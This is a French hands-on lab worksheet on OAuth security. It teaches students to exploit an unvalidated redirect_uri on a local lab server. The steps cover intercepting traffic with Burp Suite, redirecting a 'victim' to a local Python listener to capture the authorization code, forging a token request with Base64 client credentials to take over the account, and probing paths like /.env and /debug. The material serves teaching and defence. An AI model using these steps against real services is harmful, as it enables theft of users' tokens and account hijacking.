![banner](https://i.ibb.co/DPgFW2mD/banner2.png)      

# <img src="https://www.oauth.com/wp-content/themes/oauthdotcom/images/oauth_logo@2x.png" alt="oauth" width="60" height="50"> Exercice n°7 : OAuth : Mise en œuvre et vulnérabilités     
   
*****



### 👨‍🏫 Présentation  
Le protocole OAuth permet de sécuriser les authentifications via des codes et des jetons d'accès. Mais comme tous les protocoles, la sécurité dépend de la configuration mise en place.    

### 🎯 Objectifs  
Découvrir les vulnérabilités courantes d'un serveur d'authentification OAuth     
🛡️ **Objectif de défense :** Comprendre le fonctionnement d'un serveur d'authentification OAuth et le mécanisme de vérification des codes et des échanges de jetons.         
⚔️ **Objectif d'attaque :** Exploiter la vulnérabilité Open Redirect _redirect_uri_, courante sur les serveurs OAuth      


### 📚 Enoncé
    

>[!CAUTION]
> **🥤 Et si on commençait par sauvegarder ... ?**  
>Avant de commencer, faîtes un instantané de votre machine virtuelle (Ctrl+Shift+T)  
>Pour ne pas vous perdre, nommez-le "**TP7 Début**"


Exécutez le script _tp7.launcher.sh_ situé dans _/var/_ pour mettre en place le lab.  
Cela va télécharger et configurer un serveur OAuth + un client.
```   
cd /var/
sudo bash tp7.launcher.sh   
```    
N'oubliez pas de conserver les valeurs de **client_id** et **client_secret**.    
Si besoin, vous retrouverez ces éléments dans le fichier _/var/tp7-idsecret_    


Vous aurez également besoin d'utiliser l'outil **Burp Suite _Community edition_** [disponible ici](https://portswigger.net/burp/releases/professional-community-2026-3-3?requestededition=community&requestedplatform=)     
Vous pouvez suivre les étapes d'installation en suivant ce lien : [console-linux.com](https://fr.console-linux.com/?p=12232)     
ou suivre les informations données dans [les annexes du TP](https://github.com/AndromedaTech-Formation/MESSEC01/wiki/TP-n%C2%B07-%E2%80%90-OAuth-:-Mise-en-%C5%93uvre-et-vuln%C3%A9rabilit%C3%A9s#-annexes).   

#### Pendant l'installation     
Rendez-vous sur le site [oauth.com](https://www.oauth.com/playground/) pour accéder au playground accessible au public. Vous allez pouvoir vous entrainer à interpréter les échanges de jetons et de code d'accès. Celui qui nous intéresse pour cet exercice est le **flow _Authorization Code_**.   
Suivez les différentes étapes pour en analyser les échanges.     

****

Votre objectif principal est d'exploiter la vulnérabilité **_Open Redirect_** du serveur d'authentification OAuth. .   
Vous utiliserez Burp (ou n'importe quel autre outil de votre choix) pour analyser les requêtes échangées entre votre client et le serveur d'authentification et modifier le comportement du serveur grâce à vos requêtes personnalisées.         

Procédez par étape :     
- Rendez-vous sur [https://client-02.oauth.labs](https://client-02.oauth.labs)     
- Créez un nouveau compte utilisateur   (Utilisez un nom d'utilisateur et un mot de passe faciles à retenir)       
- Une fois votre compte créé, déconnectez vous         
- Retournez sur [https://client-02.oauth.labs](https://client-02.oauth.labs) et observez le comportement du bouton "Login with OAuth"   
- vérifiez si certains paramètres sont vulnérables.    


***


### Exercice n°1 : L'intercepteur        
**Observez les requêtes et interceptez le code de l'utilisateur**    

Utilisez Burp en mode proxy passif pour analyser les requêtes pendant que vous vous connectez avec votre utilisateur. Vous devriez voir le code échangé.
Le résultat attendu est sous la forme :      
```  
?code=[...]        
exemple :     
?code=iUjpsNEDN15rNDvrxB8tdl2uPi38if9aA2n4QeOhabw    
```   


***


### Exercice n°2 : Itinéraire bis     
**Forcer la redirection de l'utilisateur vers un site tiers**     

Pour notre TP, nous allons rediriger notre utilisateur vers le site **laposte.net** (site légitime du service de La Poste). Pour cela, après avoir analysé les échanges entre le client et le serveur, vous devrez modifier la requête de réponse du serveur pour changer le callback

Activez le proxy en mode interception et cliquez sur le bouton **Login with OAuth**.     
Interceptez la première requête :               
```
GET /oauth/authorize?client_id=482fa690-6e9c-4891-b27f-3834dc3d17ed&redirect_uri=https%3A%2F%2Fclient-02.oauth.labs%2Fcallback&response_type=code&scope=read%3Aprofile HTTP/2
Host: server-02.oauth.labs
Cookie: server-02=MTc3NzMyMjk2MXxia0RrSXUxSGIyNlY1eVJLMzJGcU1CdG13WnFYLTRUcmpQVUZkeFdfWFM2TmJROV96blZlV1N1YXlWZl9tR3Bha1gyLWZCTEptSmpCR3pEMzdDZ0hWa0QyeGpqTkFGNVd8Yx3LCfbLe7Ps4USIRctN7fhHTNEQuzQHs8HzEyNvSCU=
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: fr,fr-FR;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate, br
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-site
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
```    
Dans cette première requête GET, modifiez le paramètre _redirect_uri=_ afin de rediriger le client vers le site https://laposte.net    
Attention à l'encodage !    

En acceptant les prochaines requêtes, vous verrez que vous serez redirigé vers le site, sans aucune action de la part de l'utilisateur.
Imaginez maintenant que le site sur laquelle le client est redirigé est malveillant et affiche une page similaire au site légitime ...     



***


### Exercice n°3 : Déviation obligatoire        
**Forcer la redirection de l'utilisateur vers un site maitrisé**     

Nous allons utiliser un site web local pour récupérer le code sans utiliser Burp. Vous allez voir qu'un simple lien modifié suffit à contourner la demande de code.    
Mais avant :    
- Vous devez être déconnecté de votre compte utilisateur.    
- Burp doit avoir le proxy en mode passif (nous ne l'utiliserons pas).    


Ouvrez une fenêtre de terminal et lancez un serveur HTTP en Python sur le port 8000 en ayant pris soin de l'exécuter à partir d'un dossier vide :    
```    
mkdir srvhttp
cd srvhttp
python3 -m http.server 8000
```     
Pour permettre une redirection transparente pour l'utilisateur, créez une page web nommée _index.html_ qui contiendra la ligne suivante :    
```
<script>location="https://client-02.oauth.labs/"</script>
```

Faîtes maintenant un test. Ouvrez Firefox et rendez-vous sur _http://127.0.0.1:8000/index.html_, vous devriez arriver immédiatement sur _https://client-02.oauth.labs/_      

Si votre redirection fonctionne, continuez ...     

Rendez-vous sur https://client-02.oauth.labs et copiez le lien du bouton **Login with OAuth**     
Modifiez ce lien pour rediriger le client vers votre serveur maîtrisé.     

Le lien d'origine est similaire à celui-ci :     
```    
https://server-02.oauth.labs/oauth/authorize?client_id=482fa690-6e9c-4891-b27f-3834dc3d17ed&redirect_uri=https%3A%2F%2Fclient-02.oauth.labs%2Fcallback&response_type=code&scope=read%3Aprofile
```    
Une fois modifié, imaginez que vous l'envoyez à votre victime (via un raccourcisseur d'URL par exemple)... Et cliquez dessus !    

Au final, sur votre serveur Web Python, vous devriez obtenir ceci :    
```
root@mail:~/srvhttp# python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
127.0.0.1 - - [27/Apr/2026 23:55:46] "GET /index.html?code=3iAPgXojVC[.....]08TXN-3S3Ynsqc3IPvgTs HTTP/1.1" 200 -
127.0.0.1 - - [27/Apr/2026 23:57:16] "GET / HTTP/1.1" 200 -
```      
Et votre navigateur a affiché la page de login de client-02.oauth.labs. Vous n'avez rien remarqué de bizarre...      

Vous venez de voler le code de votre victime via une [attaque MITM](https://fr.wikipedia.org/wiki/Attaque_de_l%27homme_du_milieu)    

***

### Exercice n°4  : échange de bons procédés       
**Echange du code d'authentification contre un jeton d'accès**     

Nous avons maintenant notre code d'authentification (_authentication_code_). Nous devons l'échanger contre un jeton d'accès (_acces_token_) pour usurper le compte de notre utilisateur.

Petit rappel du cours pour bien comprendre les prérequis d'une demande de jeton d'accès : Plusieurs éléments essentiels sont à envoyer au serveur : l'**authentication_code**, le **client_secret** et le **client_id**

**client_id**    
C'est l'identifiant public de l'application (client) enregistrée auprès du [serveur d'autorisation](https://www.kern-it.be/fr/definitions/oauth/). Il permet au serveur de reconnaître quelle application demande l'accès.      
Exemple :     
```
d6a70416-a8ee-4b13-8fd6-cfb2a8bd2ee2
``` 

**client_secret**     
C'est une clé secrète partagée entre l'application et le serveur d'autorisation créée au moment de l'association.    
Elle prouve l'identité de l'application lors de l'échange de token (flow Authorization Code ou Client Credentials).    
Elle est censée de jamais être exposée côté client, et reste stockée sur le serveur. Mais il existe plusieurs méthodes pour l'obtenir même quand celle-ci semble être protégée.   
Exemple :      
```
3OAmvQp8uff2S91AczHWTqnF4X6DUVfl1
```  

**authorization_code** (_code d'autorisation_)

C'est un code temporaire à usage unique généré après que l'utilisateur accepte l'autorisation.     
Il est échangé contre un access_token via l'endpoint /oauth/token avec _grant_type=authorization_code_.    
Valable quelques minutes, il est lié à un _client_id_ et _redirect_uri_ spécifiques.    

Exemple de requête d'échange :     
```     
POST /oauth/token
grant_type=authorization_code
client_id=...
client_secret=...
code=VOTRE_CODE
redirect_uri=...
```     

Reprenons l'exercice.    
Nous avons vu que le paramètre _redirect_uri_ est vulnérable car modifiable côté client et non vérifié côté serveur. Grâce à nos requêtes nous obtenons déjà sans difficulté un code d'authentification unique. Il nous reste à trouver le _client_id_ et le _client_secret_.    
Le _client_id_ en revanche est plutôt facile à trouver car il est envoyé par le client au moment de la demande d'authentification.     

Reprenez les interceptions avec Burp Suite et observez à nouveau les requêtes. Vous devriez trouver le _client_id_ dans les échanges au moment de la demande d'authentification.     

```
[...]client_id=482fa690-.............[...]
```

Le _client_secret_ est un peu plus délicat à obtenir. Il existe bien plusieurs techniques, mais dans ce TP, ce n'est pas le sujet. C'est pour cela qu'il vous est fourni dès l'exécution du script d'installation (il est aussi sauvegardé dans le fichier _/var/tp7-idsecret_).     

Il reste à forger notre requête POST vers le serveur avec tous ces éléments :     
Résumons, nous avons :     
- **le endpoint :** `/oauth/token`         
- **le code d'autorisation :** `code=XXXXxxXXxxXXxX[...]`     
- **le client_secret :** `YX[...]GBTFOH7uiUA1J[...]a7HTn`     
- **le client_id :** `4[...]690-6e9c-4891-b27f-[...]`      
- **le redirect_uri :** `https%3A%2F%2Fclient-02.oauth.labs%2Fcallback`      _(par défaut)_     

Inspirez-vous d'une requête légitime interceptée avec Burp lorsque vous vous authentifiez sur le serveur, afin de l'adapter à vos besoins.    
Vous constaterez que la demande contient le paramètre **Authorization: Basic** suivi d'un contenu encodé en Base64. Il s'agit simplement du _client_id_ séparé du _client_secret_ par deux points "**:**" .               
--> Authorization: Basic **client_id**:**client_secret**       

Ce qui donne :    
Authorization: Basic NDgyZmE2OTAtNmU5Yy00ODkxLWIyN2YtMzgzNGRjM2QxN2VkOllYelBoQUdCVEZPSDd1aVVBMUoyODhWWkFVSGE3SFRu      

Burp, via l'outil **Inspector** permet d'aider au décodage d'un coup d'oeil...     

Ensuite, nous envoyons les dernières informations utiles au serveur, dans le reste de la requête, en spécifiant que nous disposons déjà d'un code d'authentification (_grant_type=authorization_code_) que nous fournissons, et sans oublier d'ajouter le _redirect_uri_ identique à celui de la requête initiale (_redirect_uri=https%3A%2F%2Fclient-02.oauth.labs%2Fcallback_).     

Voici la requête finale à envoyer :      
```
POST /oauth/token HTTP/2
Host: server-02.oauth.labs
Content-Type: application/x-www-form-urlencoded
Authorization: Basic NDgyZmE2OTAtNmU5Yy00ODkxLWIyN2YtMzgzNGRjM2QxN2VkOllYelBoQUdCVEZPSDd1aVVBMUoyODhWWkFVSGE3SFRu
Content-Length: 137

grant_type=authorization_code&code=WZufuEeEuHINmdxwpkdNgEAKFPOOtwk_2IudgJw3_sY&redirect_uri=https%3A%2F%2Fclient-02.oauth.labs%2Fcallback
```

Si votre requête est correctement forgée et valide, le serveur vous répondra en vous fournissant le jeton d'accès :     
```
HTTP/2 200 OK
Cache-Control: private, no-cache, no-store, max-age=0, no-transform
Content-Type: application/json; charset=utf-8
Date: Sat, 25 Apr 2026 23:09:42 GMT
Expires: 0
Pragma: no-cache
Referrer-Policy: no-referrer
Strict-Transport-Security: max-age=63072000
Vary: Accept-Encoding
Via: 1.1 Caddy
X-Content-Type-Options: nosniff
X-Frame-Options: deny
X-Xss-Protection: 1; mode=block

{"access_token":"eyJhbGciOiJSUzI[...]VLsSDeBZLcYV57DrJUb9qtNhWRbWKetFVxamkMx8BFRSD-olu0lumByzyI89tNAsbbRg4thgfQ","token_type":"Bearer","expires_in":3600,"refresh_token":"ZXlKaGJHY2lPaUpTVTBFdFQwRkZVQ0lzSW1WdVl5STZJa0V5TlRaSFEwMGlMQ0p[...]","scope":"read:profile"}

```

Nous avons récupéré le jeton d'accès de notre utilisateur, sans avoir eu besoin de son nom d'utilisateur ou son mot de passe ! Félicitations !    
    
***

### Exercice n°5  : Les Endpoints       
**Trouver les endpoints pour savoir ou chercher...**     

Un serveur OAuth (serveur d'autorisation) expose principalement deux endpoints standard : l'**endpoint d'autorisation** (_/authorization_ ou _/authorize_) et l'**endpoint de jeton** (_/token_).   


**L'endpoint d'autorisation** _(/authorization)_     

Son rôle est d'inviter l'utilisateur à s'authentifier et à consentir à l'accès aux ressources protégées. Il redirige ensuite vers l'URI de redirection du client avec un code d'autorisation temporaire. C'est ce que nous avons vu lors des trois premiers exercices.    
Cet endpoint s'utilise pour effectuer une demande de code _Authorization Code_ (le plus courant pour les apps web), via une **requête GET** avec paramètres comme `client_id`, `redirect_uri`, `response_type=code`, `scope`.        

**L'endpoint de jeton** _(/token)_     

Il reçoit le code d'autorisation du client (échange server-to-server) et délivre un jeton d'accès (_access token_), souvent avec un jeton de rafraîchissement (refresh token). C'est ce que nous avons vu à l'exercice 4.        
Il s'utilise avec une requête POST avec `grant_type=authorization_code`, `code`, `client_id`, `client_secret`, `redirect_uri`. Il peut aussi accepter d'autres _grant types_ comme `client_credentials`.    

Ces endpoints sont définis par la norme OAuth 2.0 ([RFC 6749](https://www.rfc-editor.org/rfc/rfc6749.html)) et peuvent varier légèrement par implémentation (Google, Auth0, etc.), mais les deux principaux sont universels      

**Autres endpoints optionnels**     

- [Endpoint de révocation (`/revoke`)](https://oa.dnc.global/?page=unarticle&id_article=14) : Pour révoquer des jetons (mentionné dans des implémentations avancées).    
- [Endpoint de validation](https://oa.dnc.global/?page=unarticle&id_article=14) (pour _resource servers_) : Permet de vérifier un jeton d'accès.    
- [Endpoint de découverte de métadonnées (`/.well-known/oauth-authorization-server`)](https://support.okta.com/help/s/article/difference-between-well-known-openid-configuration-and-oauth-authorization-server?language=en_US) : défini par la norme [RFC 8414](https://datatracker.ietf.org/doc/html/rfc8414), il permet aux clients OAuth 2.0 d'obtenir automatiquement les informations nécessaires pour interagir avec un serveur d'autorisation, sans avoir besoin de les configurer manuellement.   

**Petite différence entre OpenID et OAuth 2.0**     
L'endpoint `/.well-known/oauth-authorization-server` est spécifique à OAuth 2.0 pur, tandis que `/.well-known/openid-configuration` est utilisé par OpenID Connect (qui ajoute une couche d'authentification à OAuth 2.0). Les deux endpoints exposent des métadonnées similaires, mais le premier est destiné aux clients OAuth 2.0 qui ne nécessitent pas d'assertions d'identité.      

Dans cet exercice, nous allons tester les endpoints les plus courants afin d'obtenir des informations. Nous allons donc tester :   
```
GET /oauth/.well-known/openid-configuration HTTP/2
GET /v1/.well-known/openid-configuration HTTP/2
GET /.well-known/oauth-authorization-server HTTP/2
GET /oauth/config HTTP/2
GET /config HTTP/2
GET /.env HTTP/2
GET /debug HTTP/2
GET /admin/config HTTP/2
GET /oauth/config HTTP/2
```


L'un de ces endpoints vous répondra ceci :     
```
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Date: Wed, 29 Apr 2026 14:01:30 GMT
Referrer-Policy: no-referrer
Strict-Transport-Security: max-age=63072000
Vary: Accept-Encoding
Via: 1.1 Caddy
X-Content-Type-Options: nosniff
X-Frame-Options: deny
X-Xss-Protection: 1; mode=block

{
  "issuer":"https://server-02.oauth.labs"/,
  "authorization_endpoint":"https://server-02.oauth.labs/oauth/authorize",
  "token_endpoint":"https://server-02.oauth.labs/oauth/token",
  "jwks_uri":"https://server-02.oauth.labs/.well-known/jwks.json",
  "registration_endpoint":"https://server-02.oauth.labs/oauth/register",
  "scopes_supported":[
     "read:profile"
     ],
  "response_types_supported":[
     "code"
     ],
  "grant_types_supported":[
     "refresh_token","authorization_code"
     ],
  "token_endpoint_auth_methods_supported":[
     "client_secret_basic",
     "client_secret_post"
     ],
  "revocation_endpoint":"https://server-02.oauth.labs/oauth/revoke",
  "revocation_endpoint_auth_methods_supported":[
     "client_secret_basic","client_secret_post"
     ],
  "code_challenge_methods_supported":[
     "plain",
     "S256"
     ]
}
```

Nous obtenons un nouveau endpoint à tester : `/.well-known/jwks.json`    

Il vous permettra d'obtenir la clé publique du serveur     

```
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Date: Wed, 29 Apr 2026 19:34:25 GMT
Referrer-Policy: no-referrer
Strict-Transport-Security: max-age=63072000
Vary: Accept-Encoding
Via: 1.1 Caddy
X-Content-Type-Options: nosniff
X-Frame-Options: deny
X-Xss-Protection: 1; mode=block

{"keys":[{"alg":"RS256","e":"AQAB","kid":"01924316-6800-4804-8332-a0730422e016","kty":"RSA","n":"3MpkV_Ve9DqZiU-ODQqs_HgPWM2zAbNg_LP4MRScGkRVhDffEKYDLC3jbEDrG_OiPcO1oe5I2o7u_RVAMVBdK7MGnS41L0JE5jrzBrbX0NhN361nKuNUshKvrh8_yE7kOiSGVs695CwX0aM9NDGYRLusVMTkZ85d8W9QrRVPfk9yBTZ9w2XUmGQR9GroIN9ZBNMpJ-NI2iR8EH2ZXYNUXaOLNCIbHgNM4Yfm8eU_KGvqowbpM839EdT6GCr1qffeJ1Q_eM2yy1hxnwkcTj3x9pNohOHKSdH_zT2IuvMl9Vdu-MyiSxb7idO6JxmKybwgS39T3NDUWYEC-P8-vDHugQ","use":"sig"}]}
```

Vous pouvez utiliser des sites comme [JWT.io](https://jwt.io) pour décoder votre token JWT en utilisant la clé publique fraîchement récupérée.     

**encoded token :**     
```
eyJhbGciOiJSUzI1NiIsImtpZCI6IjAxOTI0MzE2LTY4MDAtNDgwNC04MzMyLWEwNzMwNDIyZTAxNiIsInR5cCI6ImF0K2p3dCJ9.eyJhdWQiOlsiNDgyZmE2OTAtNmU5Yy00ODkxLWIyN2YtMzgzNGRjM2QxN2VkIl0sImNsaWVudF9pZCI6IjQ4MmZhNjkwLTZlOWMtNDg5MS1iMjdmLTM4MzRkYzNkMTdlZCIsImV4cCI6MTc3NzQ3MTU0MywiaWF0IjoxNzc3NDY3OTQzLCJpc3MiOiJodHRwczovL3NlcnZlci0wMi5vYXV0aC5sYWJzIiwianRpIjoiODE4ZTMwNjItZjM2MC00ZmYzLWFkZDUtMjMyMmU2MWIwZGE5IiwibmJmIjoxNzc3NDY3OTQzLCJzY29wZSI6InJlYWQ6cHJvZmlsZSIsInN1YiI6ImMzNjg2Mzk0LThjZGEtNDczOS1iNjE1LThlYmEwM2MxYWM0MiJ9.pP1C9uJQBpOfEowg4kHKiVQhlm6xHvQKUXHh4i3_2S5rAPZ-JWDuqFAoknFrXTC7piary5WPQPmX3FUSbuvi_rrOZNU2Pxa1olaYF4w2wdgo366jpsh5o6Rt7FmYjyuVB_XvwOAeHtDBPCUSJMXGosK6Fs_JZSGEnxWjybSJ7HmyvEa4cB9xl49-2lS2o29Q3SHvxQ3TSv7TXh36_wOrAxLqREMmIgpIBZh4yhiUwfJmHyj5fOgvihnCzzFkJNpj2bbx2mfeTcubNltAXqYDDjJZjxzm06glgIrZFd3XpSG-auOjBBkH4Nm-M8o2-9oWlMdYsu0vYLZtphll6WoLzg
```

















### ❓ Questions ouvertes  

**EXERCICE N°1**    
**- A quoi correspond ce code dans les échanges ? A quoi sert-il ?**      
**- A quel moment le code est échangé entre le serveur et le client ?** _(première requête ? avant authentification ? après authentification ? ...)_     

**EXERCICE N°2**     
**- A quoi peut bien servir l'élément de redirection _redirect_uri_ dans la requête GET ?** (_redirect_uri=https%3A%2F%2Fclient-02.oauth.labs%2Fcallback_)      
**- A quoi correspond :** _response_type=code_     

**EXERCICE N°3**      
**- Savez-vous combien de temps un code reste valide par défaut ?** Attention, je ne parle pas d'un jeton, mais d'abord du code ...    

**EXERCICE N°4**     
**- A quoi correspond :** token_type":"Bearer    

**EXERCICE N°5**      
**- A quoi correspond :** "scopes_supported":["read:profile"],


***


Pour approfondir le sujet :     
- https://learn.microsoft.com/fr-fr/entra/identity-platform/v2-oauth2-auth-code-flow     
- https://docs.verify.ibm.com/verify/v2.0-fr/docs/oauth-20-client-registration          
- https://danielassani.com/courses/maitriser-lauthentification-et-lautorisation-pour-les-applications-web-modernes/lessons/maitriser-lauthentification-et-lautorisation-pour-les-applications-web-modernes-comprendre-oauth-20-et-ses-flux    
- https://www.ibm.com/fr-fr/think/topics/oauth    
- https://www.vaadata.com/blog/fr/oauth-2-0-principes-fonctionnement-et-vulnerabilites/     
- https://developers.google.com/identity/protocols/oauth2/web-server?hl=fr     
- https://www.kern-it.be/fr/definitions/oauth/    


*** 


### 🔮 Annexes 


#### Guide d'installation de Burp Suite Community Edition    

Suivez les étapes suivantes pour automatiser l'installation de Burp en ligne de commande   

**Etape 1 : Téléchargement de Burp Suite**   

```   
wget -O burpsuite_community.sh "https://portswigger.net/burp/releases/download?product=community&type=Linux"   
```   
**Etape 2 : Rendre le script exécutable**   

```   
chmod +x burpsuite_community.sh   
```   

**Etape 3 : Exécuter l'installation**    

```    
sudo ./burpsuite_community.sh    
```    

**Note:** L'installation se lancera par défaut en mode graphique. Pour utiliser le mode console, utilisez l'argument **-c** :    

```    
sudo ./burpsuite_community.sh -c    
```    

**Etape 4 : Vérifiez que Burp est correctement installé :**    

```    
ls -la /usr/local/BurpSuiteCommunity/    
```     

Le dossier d'installation doit contenir :      
- `BurpSuiteCommunity` (le programme)      
- `burpsuite_community.jar`   
- dossier `burpbrowser/`      
- dossier `jre/`    

**Pour exécuter Burp Suite Community Edition :**      

```bash    
/usr/local/BurpSuiteCommunity/BurpSuiteCommunity    
```    

**Créer un lien symbolique pour faciliter l'exécution :**    

```   
sudo ln -s /usr/local/BurpSuiteCommunity/BurpSuiteCommunity /usr/local/bin/burpsuite   
```   

**Pour exécuter Burp depuis le terminal :**
```   
burpsuite   
```   


**Désinstallation de Burp Suite**    
```    
sudo /usr/local/BurpSuiteCommunity/uninstall   
```   

**Configurer le proxy dans le navigateur Firefox**    

Par défaut, le proxy de Burp est **127.0.0.1:8080**   
Vous pouvez modifier ces paramètres dans _Burp/Proxy/Proxy settings/Proxy listeners_    
 
Ouvrez Firefox ESR et ouvrez la page des paramètres (**about:preferences#general**)     
Configuration manuelle du proxy : **127.0.0.1** Port **8080**        
Cocher la case **Utiliser également ce proxy pour HTTPS**    

Vérifiez ensuite que Burp intercepte correctement les requêtes.    


**Ajouter le certificat de Burp dans le navigateur**     
- Allez sur _http://burp_    
- Cliquez sur _CA certificate_ en haut à droite     
- Téléchargez le certificat (_cacert.der_)    
- Allez dans les paramètres de Firefox et ouvrez le gestionnaire de certificat (_Afficher les certificats_)      
- Cliquez sur _Importer ..._   
- Choisissez le certificat _cacert.der_    
- Cochez les deux cases _Confirmer cette AC..._ et validez    
Le certificat est maintenant opérationnel. Vous n'aurez plus l'avertissement de sécurité    






******

#### Commandes utiles pour le lab     
**Relancer le lab**   
Placez-vous dans le dossier oauth-labs\ et exécutez la commande : `make lab02`    




***

#### Redirection

Pour effectuer une redirection web, il existe deux méthodes simples :     
**HTML minimal (redirection via la balise _meta_)**   
```
<!DOCTYPE html><meta http-equiv="refresh" content="0; url=https://client-02.oauth.labs/">
```
Explications :     
0 = redirection immédiate (pas de délai).   
Pas de _head_, _body_ ou autre balise superflue.   


**En JavaScript (encore plus court)**     
```
<script>location="https://client-02.oauth.labs/"</script>
```   
Explications :    
location="URL" est la syntaxe la plus courte pour une redirection.    
Aucun DOM n'est chargé, donc c'est quasi instantané.    

**Au final :**     
Si vous voulez absolument aucune trace (pas même un titre ou un chargement), utilisez la version JavaScript.    
Si vous préférez une méthode plus compatible (certains navigateurs bloquent les redirections JS), utilisez la version <meta>.    


***

***
